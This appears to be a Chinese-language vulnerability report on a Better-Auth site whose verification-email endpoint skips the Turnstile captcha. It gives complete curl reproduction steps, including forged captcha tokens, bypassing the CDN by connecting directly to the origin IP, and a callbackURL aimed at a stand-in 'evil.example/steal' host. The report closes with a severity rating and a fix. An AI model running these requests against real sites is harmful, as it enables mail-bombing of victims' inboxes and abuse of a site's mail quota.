# Better-Auth `send-verification-email` 未纳入验证码闸门（匿名无限触发任意邮箱发信）

## 结论

站点用 Cloudflare Turnstile 保护认证动作，但闸门是**逐端点挂载**的。`POST /api/auth/send-verification-email` 被漏掉：

- 匿名、无 Cookie、无 Turnstile token → `HTTP 200 {"status":true}`；
- 带**伪造** `x-captcha-token: forged-aaaa` → 仍 `200 {"status":true}`（该端点根本不校验 captcha）；
- 对任意邮箱（含不存在地址）行为一致 → 可无限触发验证邮件发送，构成邮件轰炸 / 发信配额滥用原语（实际频率仅受 better-auth 自身 `rateLimiter` 约束）。

同时证明一个通用判据：**`getCaptchaConfig.appliedFunctions` 名单 ≠ 实际闸门覆盖面**（该字段只列 `login/register/forgot_password`，而 `sign-in/email`、`sign-in/username`、`request-password-reset` 实际都强制校验，唯独发信端点漏配）。

## 前置条件

- 目标后端为 Better-Auth（`/api/auth/*` 路由族）。
- 前端暴露 `authentication.getCaptchaConfig`（tRPC）或等价配置端点，可读 `provider/siteKey/appliedFunctions`。
- 零凭据：不需要账号、会话或任何验证码 token。

## 复现步骤

```bash
B=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 0) 读闸门配置（判断哪些动作被声明为受保护）

```bash
curl -sS --noproxy '*' -A "$UA" "$B/api/trpc/authentication.getCaptchaConfig"
# 200
# {"result":{"data":{"provider":"cloudflare","siteKey":"0x4AAAAAAA...",
#   "appliedFunctions":["login","register","forgot_password"]}}}
```

### 1) 主判据：匿名无 token 触发发信

```bash
curl -sS --noproxy '*' -A "$UA" -w '\n[http %{http_code} %{time_total}s]\n' \
  -X POST "$B/api/auth/send-verification-email" \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe41578@example.com"}'
# 命中：HTTP 200 {"status":true}
```

### 2) 证明它压根不校验 captcha（不是"校验了但通过了"）

```bash
curl -sS --noproxy '*' -A "$UA" -w '\n[http %{http_code}]\n' \
  -X POST "$B/api/auth/send-verification-email" \
  -H 'Content-Type: application/json' -H 'x-captcha-token: forged-aaaa' \
  -d '{"email":"probe41578@example.com"}'
# 命中：仍是 HTTP 200 {"status":true}

# 对照（同 token 打注册链，应被拒）：
curl -sS --noproxy '*' -A "$UA" -w '\n[http %{http_code}]\n' \
  -X POST "$B/api/auth/sign-up/email" -H 'Content-Type: application/json' \
  -H 'x-captcha-token: forged-aaaa' \
  -d '{"email":"probe41578@example.com","password":"Xx123456!","name":"p"}'
# 期望 400 CAPTCHA verification failed —— 证明闸门本身实现正确，只是漏挂了这个端点
```

### 3) 影响范围四对照（必须做，否则容易写错定级）

```bash
# a) 不存在邮箱：应同形同耗时 → 不是存在性枚举 oracle
curl -sS --noproxy '*' -A "$UA" -w '\n[%{http_code} %{time_total}s]\n' \
  -X POST "$B/api/auth/send-verification-email" -H 'Content-Type: application/json' \
  -d '{"email":"zzz.nonexistent.998877@example.invalid"}'

# b) 恶意回调：应被来源白名单拦下（open-redirect 面不可用）
curl -sS --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' \
  -X POST "$B/api/auth/send-verification-email" -H 'Content-Type: application/json' \
  -d '{"email":"probe41578@example.com","callbackURL":"https://evil.example/steal"}'
# 期望 403 {"message":"Invalid callbackURL","code":"INVALID_CALLBACK_URL"}

# c) 参数类型校验（证明落在了真实 handler 而非泛回落）
#    email 传 array / object → 400 "[body.email] Invalid input: expected string, received array"

# d) 方法门：GET 同路径 → 404（仅 POST 挂载）
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '[GET %{http_code}]\n' \
  "$B/api/auth/send-verification-email"
```

### 4) 绕边缘直连源站，排除「只有 CDN 边缘伪造成功」

```bash
# 源站 IP 从 DNS 历史 / 证书透明度日志取；SNI 与 Host 必须钉真实域名
curl -sS --noproxy '*' -k -w '\n[http %{http_code}]\n' \
  --resolve <domain>:443:<origin_ip> \
  -X POST "https://<domain>/api/auth/send-verification-email" \
  -H 'Content-Type: application/json' -H "Host: <domain>" \
  -d '{"email":"probe41578@example.com"}'
# 命中：HTTP/1.1 200 OK {"status":true} —— 坐实是源站自身行为
```

## 判据

必须同时成立：

1. `send-verification-email` 在 `appliedFunctions` 之外，或即使不在名单内也**实际返回 200**；
2. 匿名（无 Cookie/无 token）即 200 `{"status":true}`；
3. 伪造 token 与无 token 响应**逐字节同形**（证明不校验，而非"校验通过"）；
4. 直连源站 IP 仍 200（排除 CDN 边缘特例）。

## 失败时的常见原因

- 返回 `400 CAPTCHA verification failed`：该站点已把发信端点纳入闸门（或用了全局中间件），本条不成立。
- 返回 `404` / `404 {"code":"NOT_FOUND"}`：`emailVerification.sendOnSignUp` 关闭或该 better-auth 版本未挂载此路由。
- 返回 `429`：已触发 better-auth 内置 `rateLimiter`；说明通道存在但被限速，可隔窗口再验一次（不要持续压测）。
- 返回 `403 INVALID_CALLBACK_URL`：只是 callbackURL 白名单生效，去掉 `callbackURL` 后重试才是主判据。
- 浏览器/代理侧拿到的是 CF 挑战页：改用 `curl --noproxy '*'` 或直连源站，代理会污染结论。

## 影响与定级

- 可利用面：匿名无限次对任意邮箱发验证邮件 → 目标邮箱轰炸、发信域名信誉受损、SMTP 配额消耗。
- 不构成：账号接管、邮箱存在性枚举（响应无差异）、开放重定向（callbackURL 有白名单）。
- 建议定级 low（除非站点无任何 rateLimiter，可升 medium）。
- 修复口径：把 `send-verification-email`（及同族 `send-reset-password` / `change-email` 等所有发信动作）纳入统一 captcha 中间件，而不是逐端点手挂；并让 `appliedFunctions` 由同一份配置派生，避免口径漂移。